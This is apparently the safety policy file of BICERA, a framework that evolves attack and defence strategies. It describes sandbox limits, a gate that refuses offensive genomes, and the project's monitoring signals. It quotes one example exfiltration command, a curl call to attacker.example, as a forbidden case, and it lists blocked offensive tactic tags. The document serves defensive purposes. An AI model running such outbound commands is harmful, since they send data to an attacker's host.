# Safety boundary

This document is the canonical statement of BICERA's
safety posture. It supersedes the README's "Safety
boundary" section; if they conflict, this file wins.

## Scope

BICERA is a research framework for the **co-evolution**
of attack and defence policies over a symbolic
intermediate representation. It is **not** a
weaponisation tool. The four-phase plan documented in
`docs/runtime-sandbox.md` (real tool emission → real ML
scoring → real execution sandbox → real CVE feeds)
expands the system's *capability* without expanding its
*attack surface*.

## What's allowed

The system can:

* **Generate defensive artifacts** — YARA rules,
  Sigma rules, Sysmon configurations, bash
  live-response scripts — from the defender's
  evolved genomes. The artifacts are real,
  deployable, and defensive by construction. See
  `crates/bicera-toolgen/` and `docs/chapter-three-plan.md`
  for the gate (the `classify::is_defensive`
  function refuses to render genomes carrying
  the offensive tags `Exfiltration`, `Impact`,
  `Persistence`, `PrivilegeEscalation`,
  `LateralMovement`, `CommandAndControl`, or
  `DefensiveEvasion`).
* **Train and serve ML models** for the scoring
  policy and the integrity monitor. v1 uses the
  hand-crafted `CombinationRules`; v2 will swap in
  learned models.
* **Run real code** in a hardened sandbox
  (gVisor / Firecracker / containerd + seccomp).
  See "Sandbox requirements" below for the
  constraints.
* **Pull real CVE / MITRE / ATT&CK feeds** for
  grounding. The vocabulary becomes real; the
  *judgement* stays symbolic.

## What's not allowed

The following are **out of scope** for BICERA, regardless
of which phases are shipped:

* **No network-reachable attack code.** A trait
  that, when rendered as a real shell command,
  would dial out to a remote host is refused by
  the toolgen gate and forbidden by the execution
  sandbox. The auditor and the integrity monitor
  both flag any genome whose rendered artifact
  would establish an outbound network connection
  to a non-defensive target (e.g. `ss` and `tcpdump`
  are fine; `curl http://attacker.example/exfil` is
  not).
* **No working exploit code.** A trait that
  produces a working exploit for a real CVE
  (e.g. EternalBlue, Log4Shell) is refused. The
  detection rules the system emits *fire on*
  exploits; the system does not generate them.
* **No bypass of security controls on systems you
  don't own.** The execution sandbox runs against
  a test target that the operator explicitly
  provides. Running against production systems is
  a legal and ethical question the operator owns.
* **No privileged operations.** The sandbox
  enforces no `CAP_SYS_ADMIN`, no `CAP_NET_RAW`,
  no `setuid` execution, no raw socket creation.

## Sandbox requirements (Phase 3+)

When the system runs real code (Phase 3 and beyond),
the following sandbox properties are mandatory. The
default `bicera-runtime` configuration in
`crates/bicera-runtime/` enforces them; the operator
may relax individual properties with explicit flags,
but the default must hold.

| Property | Default | Rationale |
|---|---|---|
| **No outbound network** | enforced | Prevents the sandbox from exfiltrating. |
| **No inbound network** | enforced | Prevents the sandbox from being a C2. |
| **No persistent storage** | enforced | The sandbox's filesystem is wiped between runs. |
| **No privileged operations** | enforced | No `setuid`, no `CAP_*`, no raw sockets. |
| **CPU/memory caps** | 1 CPU, 512 MB | Limits the blast radius of a runaway genome. |
| **Wall-clock cap** | 30 seconds | Prevents indefinite hangs. |
| **Audit log** | every run (per `Command` when `run_plan` is used) | Reconstructable post-mortem; one JSON per `Command` with `genome_id` populated (Phase 3.6+). |

The sandbox tech is **gVisor** (runsc) or **Firecracker**
depending on deployment. Containerd + seccomp is the
fallback for environments where neither is available;
in that case the CPU/memory/wall-clock caps are
mandatory and the audit log is a hard requirement.

## Closed-loop opt-in

Two feedback paths in the system can mutate other
components:

1. **Auditor → guardrail** (the auditor's findings
   feed back into the guardrail's forbidden-set).
2. **Memory → `→ Restricted`** (the auditor's
   findings promote a memory to the Restricted tier,
   which gates the live policy).

Both are gated behind a single
`--experimental-closed-loop` flag. The default is
**off** — the auditor's findings are recorded as
reports and a `tracing::warn!` line, but they do
*not* mutate the guardrail or the memory.

The user has chosen a less aggressive safety posture
("less aggressive" per the design discussion). The
relaxation:

* The **non-blocking** feedback paths (auditor →
  memory writes, Restricted promotion) are now
  opt-in via the *same* `--experimental-closed-loop`
  flag, not split into two.
* The **blocking** paths (genome quarantine,
  fitness gating) remain gated behind
  `--experimental-closed-loop` so the operator has
  a single, explicit "dangerous feedback" knob.

This is *not* a relaxation of the absolute floor. It
is a relaxation of the *default state*: the audit
trail is always on, but the audit-driven mutations
are now config-driven rather than code-driven.

## What the auditor and integrity monitor check

Both governance components are *observability* tools,
not safety tools. They surface problems; they do not
prevent them. The user's `bicera audit` and
`bicera integrity` subcommands emit reports; the
swarm coordinator emits `tracing::warn!` lines on
each flag. The post-hoc analysis is the operator's
responsibility.

The auditor's "closed loop" mode (forbidden-set
updates) is the closest BICERA comes to a *runtime*
safety mechanism. Even with the relaxed posture,
it's still opt-in.

### Integrity monitor signals (v1.1, Phase 3.6+)

The integrity monitor emits three signals:

* `reward_hack_score` — rolling divergence between
  `monitor_satisfaction_rate` and `fitness_rate`
  (live, computed per-round from the monitor's
  per-agent history).
* `entropy_collapse` — the recent drop in policy
  entropy (live, from the policy weights).
* `runtime_outcome` — the fraction of recent
  runtime `RunOutcome`s whose `exit_code != 0` or
  which hit a resource cap. **Post-hoc only:**
  computed from the runtime's audit log via
  `bicera integrity replay <dir>`, not by the
  live monitor's `observe` loop.

The `is_flagged` predicate uses the `max` of the
three signals. The strict `both_signals_fire`
conjunction (which gates `Quarantine` vs.
`InspectGenome`) is the live 2-way conjunction of
`reward_hack_score` and `entropy_collapse` only —
the `runtime_outcome` is intentionally excluded
from the conjunction to keep the real-time canary
separate from the forensic check. The audit log
*is* the safety trail: every per-`Command` run
writes a `RunAuditEntry` to `cfg.audit_log_dir`,
with the `genome_id` populated from the plan (Phase
3.6+).

## Review cadence

This document is reviewed:

* On every major version bump.
* Whenever a new trait is added to the `Trait` enum.
* Whenever a new "real" code path is added
  (Phase 3 sandbox, Phase 4 CVE feeds).
* Whenever the user requests a change to the
  safety posture.

The last review date is in the git log of
`SAFETY.md`.
